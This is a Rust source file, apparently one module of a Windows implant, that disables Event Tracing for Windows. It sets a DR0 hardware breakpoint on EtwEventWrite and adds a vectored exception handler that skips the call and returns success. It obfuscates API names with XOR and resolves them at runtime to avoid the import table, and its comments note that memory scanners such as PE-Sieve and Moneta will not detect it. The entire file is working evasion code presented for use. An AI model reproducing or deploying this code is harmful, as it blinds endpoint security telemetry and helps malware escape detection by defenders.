// evasion.rs — ETW bypass via hardware breakpoint
//
// Sets a hardware breakpoint (DR0) on EtwEventWrite and installs a
// Vectored Exception Handler.  When EtwEventWrite is called, the
// processor raises #DB before executing the first instruction.
// The VEH catches it, sets RAX = 0 (STATUS_SUCCESS), redirects RIP
// to the return address, and resumes — the function never executes.
//
// No bytes are modified in ntdll — PE-Sieve and Moneta see no
// function hooks or modified code.
//
// All API names XOR-obfuscated.  GetThreadContext / SetThreadContext /
// AddVectoredExceptionHandler resolved at runtime via GetProcAddress
// to keep them out of the IAT.
//
// The breakpoint covers the calling thread only.  Worker threads
// spawned by WinHTTP etc. are not covered but generate no interesting
// ETW telemetry.

use std::ffi::c_void;
use windows::core::PCSTR;
use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress};

// ── Compile-time XOR obfuscation ─────────────────────────────────────────────

const KEY: u8 = 0x4E;

const fn obf<const N: usize>(s: &[u8; N]) -> [u8; N] {
    let mut out = [0u8; N];
    let mut i = 0;
    while i < N { out[i] = s[i] ^ KEY; i += 1; }
    out
}

fn dec(enc: &[u8]) -> Vec<u8> { enc.iter().map(|&b| b ^ KEY).collect() }

const OBF_NTDLL:     [u8; 10] = obf(b"ntdll.dll\0");
const OBF_K32:       [u8; 13] = obf(b"kernel32.dll\0");
const OBF_ETW_FN:    [u8; 14] = obf(b"EtwEventWrite\0");
const OBF_ADD_VEH:   [u8; 28] = obf(b"AddVectoredExceptionHandler\0");
const OBF_GET_CTX:   [u8; 17] = obf(b"GetThreadContext\0");
const OBF_SET_CTX:   [u8; 17] = obf(b"SetThreadContext\0");
const OBF_CUR_THR:   [u8; 17] = obf(b"GetCurrentThread\0");

// ── AMD64 CONTEXT offsets ────────────────────────────────────────────────────

const CTX_SIZE:   usize = 0x4D0; // sizeof(CONTEXT) on x86-64
const OFF_FLAGS:  usize = 0x030; // ContextFlags
const OFF_DR0:    usize = 0x048;
const OFF_DR7:    usize = 0x070;
const OFF_RAX:    usize = 0x078;
const OFF_RSP:    usize = 0x098;
const OFF_RIP:    usize = 0x0F8;

const CONTEXT_DEBUG_REGISTERS: u32 = 0x0010_0010; // CONTEXT_AMD64 | 0x10

// ── Global: EtwEventWrite address for VEH ────────────────────────────────────

static mut ETW_ADDR: u64 = 0;

// ── VEH handler ──────────────────────────────────────────────────────────────
//
// EXCEPTION_POINTERS layout:
//   +0  *EXCEPTION_RECORD    → ExceptionCode (u32) at offset 0
//   +8  *CONTEXT             → fields at known offsets above

unsafe extern "system" fn etw_veh(info: *mut c_void) -> i32 {
    let ptrs   = info as *const *const u8;
    let record = *ptrs;                    // EXCEPTION_RECORD*
    let ctx    = *ptrs.add(1) as *mut u8;  // CONTEXT*

    let code = *(record as *const u32);       // ExceptionCode
    let rip  = *(ctx.add(OFF_RIP) as *const u64);

    if code == 0x8000_0004 && rip == ETW_ADDR {
        // Return STATUS_SUCCESS without executing EtwEventWrite
        *(ctx.add(OFF_RAX) as *mut u64) = 0;

        let rsp = *(ctx.add(OFF_RSP) as *const u64);
        *(ctx.add(OFF_RIP) as *mut u64) = *(rsp as *const u64); // pop return addr
        *(ctx.add(OFF_RSP) as *mut u64) = rsp + 8;

        return -1; // EXCEPTION_CONTINUE_EXECUTION
    }
    0 // EXCEPTION_CONTINUE_SEARCH
}

// ── Entry point ──────────────────────────────────────────────────────────────

pub fn evade() {
    unsafe { let _ = setup(); }
}

pub fn rearm() {
    unsafe { let _ = rearm_dr0(); }
}

unsafe fn rearm_dr0() -> windows::core::Result<()> {
    let addr = ETW_ADDR;
    if addr == 0 { return Ok(()); }

    let k32_name = dec(&OBF_K32);
    let h_k32 = GetModuleHandleA(PCSTR(k32_name.as_ptr()))?;

    let n_ctx = dec(&OBF_GET_CTX);
    let get_ctx: FnGetCtx = std::mem::transmute(
        GetProcAddress(h_k32, PCSTR(n_ctx.as_ptr()))
            .ok_or_else(windows::core::Error::from_win32)?,
    );
    let n_sctx = dec(&OBF_SET_CTX);
    let set_ctx: FnSetCtx = std::mem::transmute(
        GetProcAddress(h_k32, PCSTR(n_sctx.as_ptr()))
            .ok_or_else(windows::core::Error::from_win32)?,
    );
    let n_thr = dec(&OBF_CUR_THR);
    let get_cur_thr: FnGetCurThr = std::mem::transmute(
        GetProcAddress(h_k32, PCSTR(n_thr.as_ptr()))
            .ok_or_else(windows::core::Error::from_win32)?,
    );

    let thread = get_cur_thr();

    #[repr(C, align(16))]
    struct Ctx([u8; CTX_SIZE]);
    let mut ctx = Ctx([0u8; CTX_SIZE]);
    let p = ctx.0.as_mut_ptr();

    *(p.add(OFF_FLAGS) as *mut u32) = CONTEXT_DEBUG_REGISTERS;

    if get_ctx(thread, p) == 0 {
        return Ok(());
    }

    let current_dr0 = *(p.add(OFF_DR0) as *const u64);
    if current_dr0 == addr {
        return Ok(());
    }

    *(p.add(OFF_DR0) as *mut u64) = addr;
    let dr7 = *(p.add(OFF_DR7) as *const u64);
    *(p.add(OFF_DR7) as *mut u64) = (dr7 & !0x000F_0003) | 0x0000_0001;

    set_ctx(thread, p);
    Ok(())
}

// ── Dynamic API types ────────────────────────────────────────────────────────

type FnAddVeh     = unsafe extern "system" fn(u32, unsafe extern "system" fn(*mut c_void) -> i32) -> *mut c_void;
type FnGetCtx     = unsafe extern "system" fn(*mut c_void, *mut u8) -> i32;
type FnSetCtx     = unsafe extern "system" fn(*mut c_void, *const u8) -> i32;
type FnGetCurThr  = unsafe extern "system" fn() -> *mut c_void;

unsafe fn setup() -> windows::core::Result<()> {
    // ── Resolve EtwEventWrite address ────────────────────────────────────────
    let ntdll_name = dec(&OBF_NTDLL);
    let etw_name   = dec(&OBF_ETW_FN);
    let h_ntdll    = GetModuleHandleA(PCSTR(ntdll_name.as_ptr()))?;
    let etw_addr   = GetProcAddress(h_ntdll, PCSTR(etw_name.as_ptr()))
        .ok_or_else(windows::core::Error::from_win32)? as u64;

    ETW_ADDR = etw_addr;

    // ── Resolve kernel32 helpers ─────────────────────────────────────────────
    let k32_name   = dec(&OBF_K32);
    let h_k32      = GetModuleHandleA(PCSTR(k32_name.as_ptr()))?;

    macro_rules! resolve {
        ($obf:expr, $ty:ty) => {{
            let n = dec(&$obf);
            std::mem::transmute::<_, $ty>(
                GetProcAddress(h_k32, PCSTR(n.as_ptr()))
                    .ok_or_else(windows::core::Error::from_win32)?,
            )
        }};
    }

    let add_veh:     FnAddVeh    = resolve!(OBF_ADD_VEH,  FnAddVeh);
    let get_ctx:     FnGetCtx    = resolve!(OBF_GET_CTX,  FnGetCtx);
    let set_ctx:     FnSetCtx    = resolve!(OBF_SET_CTX,  FnSetCtx);
    let get_cur_thr: FnGetCurThr = resolve!(OBF_CUR_THR,  FnGetCurThr);

    // ── Install VEH (first = 1 → called before any other handler) ────────────
    add_veh(1, etw_veh);

    // ── Set DR0 hardware breakpoint on current thread ────────────────────────
    let thread = get_cur_thr();

    #[repr(C, align(16))]
    struct Ctx([u8; CTX_SIZE]);
    let mut ctx = Ctx([0u8; CTX_SIZE]);
    let p = ctx.0.as_mut_ptr();

    // Ask for debug registers only
    *(p.add(OFF_FLAGS) as *mut u32) = CONTEXT_DEBUG_REGISTERS;

    if get_ctx(thread, p) == 0 {
        // GetThreadContext failed — fall back silently
        return Ok(());
    }

    // DR0 = EtwEventWrite
    *(p.add(OFF_DR0) as *mut u64) = etw_addr;

    // DR7: enable DR0 local breakpoint, execution, 1-byte length
    //   bit  0     : L0  = 1 (local enable DR0)
    //   bits 16-17 : R/W0 = 00 (break on execution)
    //   bits 18-19 : LEN0 = 00 (1 byte)
    let dr7 = *(p.add(OFF_DR7) as *const u64);
    *(p.add(OFF_DR7) as *mut u64) = (dr7 & !0x000F_0003) | 0x0000_0001;

    set_ctx(thread, p);

    Ok(())
}
